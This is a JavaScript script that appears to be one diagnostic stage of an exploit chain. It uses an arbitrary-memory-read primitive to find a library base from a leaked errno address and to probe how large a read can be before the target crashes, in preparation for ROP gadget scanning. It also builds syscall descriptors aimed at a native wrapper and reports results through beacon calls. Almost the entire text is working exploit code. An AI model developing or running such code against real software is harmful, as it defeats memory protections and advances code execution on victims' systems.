// errno-fix step 1b (diagnostic): find the max SAFE read_memory() size. The gadget scan
// hard-crashed on read_memory(lk_base, 0x10000) with no catchable throw -> the CSS-AAR has
// a practical size limit below 64KiB. Ladder ascending; beacon BEFORE each attempt and flush,
// so the last "trying" line with no matching "ok" line is the crashing size. Read-only + getpid.
// Back up payload.js to a UNIQUE name first.

const SYS_GETPID = 0x14;
function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }
function poc_run() { return [poc_syscall(SYS_GETPID, [])]; }

const SIZES = [0x40, 0x100, 0x400, 0x800, 0x1000, 0x2000, 0x4000, 0x8000];

function poc_main() {
  try {
    if (typeof OFFSETS === 'undefined' || !native_context) { beacon('AAR', 'no ctx'); flush_beacons(); return; }
    const lk = native_context.targets.errno_fn - OFFSETS.lk_errno;
    beacon('AAR', `lk_base=0x${lk.toString(16)}`);
    flush_beacons();

    let maxOk = 0;
    for (const sz of SIZES) {
      beacon('AAR', `trying 0x${sz.toString(16)}`);
      flush_beacons();
      let buf;
      try {
        buf = read_memory(lk, sz, 'AAR');
      } catch (e) {
        beacon('AAR', `0x${sz.toString(16)} THREW ${String((e && e.message) || e).slice(0, 40)}`);
        flush_beacons();
        continue;
      }
      // first 8 bytes as a sanity signature (expect ELF 7f 45 4c 46 at base, or code bytes)
      let sig = '';
      for (let j = 0; j < 8 && j < sz; j++) sig += ('00' + buf[j].toString(16)).slice(-2);
      maxOk = sz;
      beacon('AAR', `0x${sz.toString(16)} OK len=${buf.length} sig=${sig}`);
      flush_beacons();
    }
    beacon('AAR', `VERDICT max_safe_read=0x${maxOk.toString(16)}`);
    flush_beacons();
  } catch (e) {
    beacon('AAR', `EXC ${String((e && e.message) || e).slice(0, 80)}`);
    flush_beacons();
  }
}
